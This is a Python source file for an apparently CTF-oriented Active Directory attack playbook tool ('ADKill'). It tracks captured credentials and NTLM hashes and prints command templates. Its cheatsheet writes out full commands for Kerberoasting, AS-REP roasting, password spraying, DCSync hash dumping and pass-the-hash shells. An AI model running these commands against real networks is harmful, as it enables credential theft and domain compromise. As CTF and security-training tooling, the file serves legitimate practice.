#!/usr/bin/env python3
"""ADKill - CTF AD Playbook Engine (Caldera-style, no auto execution)."""

import sys
import os

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.text import Text
from rich.columns import Columns
from rich.prompt import Prompt, IntPrompt, Confirm
from rich import box

from techniques import PHASES, TECHNIQUES
from session import (
    new_session, load_session, save_session, add_cred, add_hash,
    add_finding, mark_done, get_vars,
)
from engine import (
    suggest_next, get_technique, get_phase_techniques, get_progress,
    FINDING_LABELS,
)

console = Console()

BANNER = r"""
[bold red]    _    ____  _  ___ _ _ [/]
[bold red]   / \  |  _ \| |/ (_) | |[/]
[bold red]  / _ \ | | | | ' /| | | |[/]
[bold red] / ___ \| |_| | . \| | | |[/]
[bold red]/_/   \_\____/|_|\_\_|_|_|[/]
[dim]CTF AD Playbook Engine - inspired by MITRE Caldera[/dim]
"""


def show_banner():
    console.print(BANNER)


def show_status(session):
    cred_count = len(session["creds"])
    hash_count = len(session["hashes"])
    finding_count = len(session["findings"])
    done_count = len([t for t in session["techniques_done"] if t["success"]])
    fail_count = len([t for t in session["techniques_done"] if not t["success"]])

    info = Table(show_header=False, box=None, padding=(0, 2))
    info.add_column(style="bold cyan")
    info.add_column()
    info.add_row("Target", f"{session['dc_ip']} ({session['domain']})")
    info.add_row("Creds", f"{cred_count} accounts")
    info.add_row("Hashes", f"{hash_count} NT hashes")
    info.add_row("Findings", f"{finding_count} discoveries")
    info.add_row("Techniques", f"[green]{done_count} OK[/] / [red]{fail_count} fail[/]")
    console.print(Panel(info, title="[bold]Current session[/]", border_style="cyan"))


def show_main_menu():
    table = Table(show_header=False, box=box.SIMPLE, padding=(0, 2))
    table.add_column(style="bold yellow", width=4)
    table.add_column()
    table.add_row("1", "Phases & techniques (catalog)")
    table.add_row("2", "Next steps (decision engine)")
    table.add_row("3", "Generate a command")
    table.add_row("4", "Add a finding / cred / hash")
    table.add_row("5", "Progress (kill chain)")
    table.add_row("6", "Quick cheatsheet")
    table.add_row("7", "Collected creds & hashes")
    table.add_row("8", "Edit the session (IP, domain, DC host)")
    table.add_row("0", "Quit")
    console.print(table)


def menu_phases(session):
    while True:
        console.print("\n[bold underline]Attack phases[/]\n")
        for i, phase in enumerate(PHASES):
            techs = get_phase_techniques(phase["id"])
            done = sum(1 for t in session["techniques_done"] if t["success"] and t["id"] in {x["id"] for x in techs})
            console.print(f"  [yellow]{i+1}[/] {phase['name']} ({done}/{len(techs)} techniques)")
        console.print(f"  [yellow]0[/] Back")

        choice = Prompt.ask("\nPhase", default="0")
        if choice == "0":
            break
        try:
            idx = int(choice) - 1
            if 0 <= idx < len(PHASES):
                menu_phase_detail(session, PHASES[idx])
        except ValueError:
            pass


def menu_phase_detail(session, phase):
    techs = get_phase_techniques(phase["id"])
    done_ids = {t["id"] for t in session["techniques_done"] if t["success"]}
    fail_ids = {t["id"] for t in session["techniques_done"] if not t["success"]}

    while True:
        console.print(f"\n[bold underline]Phase {phase['num']} - {phase['name']}[/]\n")
        for i, tech in enumerate(techs):
            status = "[green]OK[/]" if tech["id"] in done_ids else "[red]FAIL[/]" if tech["id"] in fail_ids else "[dim]--[/]"
            console.print(f"  [yellow]{i+1}[/] {status} {tech['name']} [dim]({tech['mitre']})[/]")
        console.print(f"  [yellow]0[/] Back")

        choice = Prompt.ask("\nTechnique", default="0")
        if choice == "0":
            break
        try:
            idx = int(choice) - 1
            if 0 <= idx < len(techs):
                show_technique(session, techs[idx])
        except ValueError:
            pass


def show_technique(session, tech):
    v = get_vars(session)
    console.print()

    # Header
    console.print(Panel(
        f"[bold]{tech['name']}[/]\n[dim]MITRE ATT&CK: {tech['mitre']}[/]",
        border_style="red",
    ))

    # Tools table
    tool_table = Table(title="Available tools", box=box.ROUNDED, show_lines=True)
    tool_table.add_column("Tool", style="bold", width=18)
    tool_table.add_column("Command", style="green")
    tool_table.add_column("Note", style="dim", width=30)

    for name, info in tech["tools"].items():
        cmd = info["cmd"]
        try:
            cmd = cmd.format(**v)
        except KeyError:
            pass
        marker = " [bold yellow]*[/]" if name == tech.get("recommended") else ""
        tool_table.add_row(f"{name}{marker}", cmd, info["note"])
    console.print(tool_table)

    # Crack commands if present
    if "crack" in tech:
        console.print("\n[bold magenta]Cracking:[/]")
        for tool, cmd in tech["crack"].items():
            try:
                cmd = cmd.format(**v)
            except KeyError:
                pass
            console.print(f"  [cyan]{tool}[/]: [green]{cmd}[/]")

    # Detection
    console.print(f"\n[bold blue]Detection:[/] {tech['detect']}")

    # Decision
    console.print(f"[bold magenta]Decision:[/] {tech['decision']}")

    # Mark done?
    console.print()
    action = Prompt.ask(
        "[dim]Mark as[/]",
        choices=["ok", "fail", "skip"],
        default="skip",
    )
    if action == "ok":
        mark_done(session, tech["id"], success=True)
        console.print("[green]Marked as success.[/]")
    elif action == "fail":
        mark_done(session, tech["id"], success=False)
        console.print("[red]Marked as failed.[/]")


def menu_suggest(session):
    suggestions = suggest_next(session)
    if not suggestions:
        console.print("\n[yellow]No suggestion - add findings first (option 4).[/]")
        return

    console.print("\n[bold underline]Suggested next steps[/]\n")
    for i, s in enumerate(suggestions):
        tech = s["technique"]
        console.print(f"  [yellow]{i+1}[/] [bold]{tech['name']}[/] [dim]({tech['mitre']})[/]")
        console.print(f"      [italic]{s['reason']}[/]")

    console.print(f"\n  [yellow]0[/] Back")
    choice = Prompt.ask("\nDetail", default="0")
    if choice != "0":
        try:
            idx = int(choice) - 1
            if 0 <= idx < len(suggestions):
                show_technique(session, suggestions[idx]["technique"])
        except ValueError:
            pass


def menu_generate(session):
    v = get_vars(session)
    console.print("\n[bold underline]Generate a command[/]")
    console.print("[dim]Enter the technique ID (e.g. kerberoast, dcsync, pth)[/]\n")

    all_ids = [t["id"] for t in TECHNIQUES]
    for t in TECHNIQUES:
        console.print(f"  [dim]{t['id']:22s}[/] {t['name']}")

    tech_id = Prompt.ask("\nTechnique ID")
    tech = get_technique(tech_id)
    if not tech:
        console.print(f"[red]Technique '{tech_id}' not found.[/]")
        return

    console.print(f"\n[bold]{tech['name']}[/] - tools:\n")
    tool_names = list(tech["tools"].keys())
    for i, name in enumerate(tool_names):
        marker = " *" if name == tech.get("recommended") else ""
        console.print(f"  [yellow]{i+1}[/] {name}{marker}")

    idx = IntPrompt.ask("Tool", default=1) - 1
    if 0 <= idx < len(tool_names):
        tool = tech["tools"][tool_names[idx]]
        cmd = tool["cmd"]

        # Ask for missing vars
        placeholders = set()
        import re
        for m in re.finditer(r"\{(\w+)\}", cmd):
            key = m.group(1)
            if v.get(key, "").endswith("...") or v.get(key, "").isupper():
                placeholders.add(key)

        for ph in sorted(placeholders):
            val = Prompt.ask(f"  {ph}", default=v.get(ph, ""))
            v[ph] = val

        try:
            cmd = cmd.format(**v)
        except KeyError:
            pass
        console.print(f"\n[bold green]Command:[/]\n")
        console.print(Panel(cmd, border_style="green"))

        if "crack" in tech:
            console.print("[bold magenta]Cracking:[/]")
            for cname, ccmd in tech["crack"].items():
                try:
                    ccmd = ccmd.format(**v)
                except KeyError:
                    pass
                console.print(f"  [green]{ccmd}[/]")


def menu_add(session):
    while True:
        console.print("\n[bold underline]Add[/]\n")
        console.print("  [yellow]1[/] Credential (user:pass)")
        console.print("  [yellow]2[/] NTLM hash (user:hash)")
        console.print("  [yellow]3[/] Finding (discovery)")
        console.print("  [yellow]4[/] Attacker IP")
        console.print("  [yellow]5[/] DC hostname")
        console.print("  [yellow]0[/] Back")

        choice = Prompt.ask("\nChoice", default="0")
        if choice == "0":
            break
        elif choice == "1":
            user = Prompt.ask("User")
            password = Prompt.ask("Password")
            source = Prompt.ask("Source", default="manual")
            add_cred(session, user, password, source)
            add_finding(session, "cred-found")
            console.print(f"[green]Cred added: {user}[/]")
        elif choice == "2":
            user = Prompt.ask("User")
            ntlm = Prompt.ask("NTLM hash")
            add_hash(session, user, ntlm)
            if user == "administrator":
                add_finding(session, "admin-hash")
                add_finding(session, "domain-admin")
            if user == "krbtgt":
                add_finding(session, "krbtgt-hash")
            console.print(f"[green]Hash added: {user}[/]")
        elif choice == "3":
            console.print("\n[bold]Available findings:[/]")
            labels = list(FINDING_LABELS.items())
            for i, (fid, label) in enumerate(labels):
                already = "[green]*[/] " if fid in session["findings"] else "  "
                console.print(f"  {already}[yellow]{i+1:2d}[/] {label} [dim]({fid})[/]")
            nums = Prompt.ask("Numbers (comma for several)")
            for n in nums.split(","):
                try:
                    idx = int(n.strip()) - 1
                    if 0 <= idx < len(labels):
                        add_finding(session, labels[idx][0])
                        console.print(f"  [green]+[/] {labels[idx][1]}")
                except ValueError:
                    pass
        elif choice == "4":
            ip = Prompt.ask("Attacker IP")
            session["attacker_ip"] = ip
            save_session(session)
            console.print(f"[green]Attacker IP: {ip}[/]")
        elif choice == "5":
            hostname = Prompt.ask("DC hostname (e.g. dc01)")
            session["dc_host"] = hostname
            save_session(session)
            console.print(f"[green]DC host: {hostname}[/]")


def menu_progress(session):
    progress = get_progress(session)
    console.print("\n[bold underline]Kill Chain - Progress[/]\n")

    for p in progress:
        phase = p["phase"]
        bar_done = p["done"]
        bar_total = p["total"]
        bar_fail = p["failed"]

        pct = int(bar_done / bar_total * 100) if bar_total > 0 else 0
        bar = "[green]" + "█" * bar_done + "[/]" + "[red]" + "█" * bar_fail + "[/]" + "[dim]" + "░" * (bar_total - bar_done - bar_fail) + "[/]"

        console.print(f"  Phase {phase['num']} [bold]{phase['name']:30s}[/] {bar} {pct}%")

        for t in p["techniques"]:
            if t["id"] in p["done_ids"]:
                console.print(f"    [green]  ✓ {t['name']}[/]")
            elif t["id"] in p["failed_ids"]:
                console.print(f"    [red]  ✗ {t['name']}[/]")

    console.print()


def menu_cheatsheet(session):
    v = get_vars(session)
    console.print("\n[bold underline]Quick cheatsheet - the most common commands[/]\n")

    quick = [
        ("Scan", f"nmap -sC -sV -Pn {v['dc_ip']}"),
        ("LDAP anon", f'ldapsearch -x -H ldap://{v["dc_ip"]} -b "{v["base_dn"]}" "(&(objectClass=user)(objectCategory=person))" sAMAccountName userAccountControl'),
        ("AS-REP", f"impacket-GetNPUsers {v['domain']}/ -usersfile users.txt -dc-ip {v['dc_ip']} -no-pass -format hashcat -outputfile asrep.txt"),
        ("Crack ASREP", f"hashcat -m 18200 asrep.txt {v['wordlist']}"),
        ("Spray", f"nxc smb {v['dc_ip']} -u users.txt -p 'Password1' --no-bruteforce --continue-on-success"),
        ("BloodHound", f"bloodhound-python -c All -d {v['domain']} -u '{v['user']}' -p '{v['pass']}' -dc {v['dc_ip']} -ns {v['dc_ip']}"),
        ("Shares", f"nxc smb {v['dc_ip']} -u '{v['user']}' -p '{v['pass']}' --shares"),
        ("Kerberoast", f"impacket-GetUserSPNs {v['domain']}/'{v['user']}':'{v['pass']}' -dc-ip {v['dc_ip']} -request -outputfile kerb.txt"),
        ("Crack TGS", f"hashcat -m 13100 kerb.txt {v['wordlist']}"),
        ("DCSync", f"impacket-secretsdump {v['domain']}/'{v['user']}':'{v['pass']}'@{v['dc_ip']} -just-dc"),
        ("PtH", f"nxc smb {v['dc_ip']} -u administrator -H {v['ntlm_hash']}"),
        ("PtH shell", f"impacket-psexec {v['domain']}/administrator@{v['dc_ip']} -hashes :{v['ntlm_hash']}"),
        ("ADCS", f"certipy-ad find -u '{v['user']}@{v['domain']}' -p '{v['pass']}' -dc-ip {v['dc_ip']} -vulnerable -stdout"),
    ]

    table = Table(box=box.SIMPLE, show_lines=True)
    table.add_column("Step", style="bold cyan", width=12)
    table.add_column("Command", style="green")
    for name, cmd in quick:
        table.add_row(name, cmd)
    console.print(table)


def menu_creds(session):
    console.print("\n[bold underline]Collected credentials[/]\n")
    if session["creds"]:
        table = Table(box=box.ROUNDED)
        table.add_column("User", style="bold")
        table.add_column("Password", style="green")
        table.add_column("Source", style="dim")
        for c in session["creds"]:
            table.add_row(c["user"], c["pass"], c.get("source", ""))
        console.print(table)
    else:
        console.print("[dim]No credential.[/]")

    if session["hashes"]:
        console.print("\n[bold underline]NTLM hashes[/]\n")
        table = Table(box=box.ROUNDED)
        table.add_column("User", style="bold")
        table.add_column("NTLM", style="red")
        for user, h in session["hashes"].items():
            table.add_row(user, h)
        console.print(table)


def menu_edit_session(session):
    console.print("\n[bold underline]Edit the session[/]\n")
    session["dc_ip"] = Prompt.ask("DC IP", default=session["dc_ip"])
    session["domain"] = Prompt.ask("Domain", default=session["domain"])
    session["dc_host"] = Prompt.ask("DC hostname", default=session.get("dc_host", "dc01"))
    session["interface"] = Prompt.ask("Interface", default=session.get("interface", "eth0"))
    new_base = session["domain"].split(".")
    default_base = ",".join(f"dc={p}" for p in new_base)
    session["base_dn"] = Prompt.ask("Base DN", default=session.get("base_dn", default_base))
    save_session(session)
    console.print("[green]Session updated.[/]")


def setup_new():
    console.print("\n[bold]New CTF session[/]\n")
    dc_ip = Prompt.ask("DC IP")
    domain = Prompt.ask("Domain (e.g. htb.local)")
    interface = Prompt.ask("Interface", default="eth0")
    return new_session(dc_ip, domain, interface=interface)


def main():
    show_banner()

    session = load_session()
    if session:
        console.print(f"[dim]Existing session found ({session['domain']})[/]")
        if not Confirm.ask("Resume?", default=True):
            session = setup_new()
    else:
        session = setup_new()

    while True:
        console.print()
        show_status(session)
        show_main_menu()
        choice = Prompt.ask("\n[bold]>>[/]", default="0")

        if choice == "0":
            console.print("[dim]Session saved. Bye.[/]")
            break
        elif choice == "1":
            menu_phases(session)
        elif choice == "2":
            menu_suggest(session)
        elif choice == "3":
            menu_generate(session)
        elif choice == "4":
            menu_add(session)
        elif choice == "5":
            menu_progress(session)
        elif choice == "6":
            menu_cheatsheet(session)
        elif choice == "7":
            menu_creds(session)
        elif choice == "8":
            menu_edit_session(session)


if __name__ == "__main__":
    main()
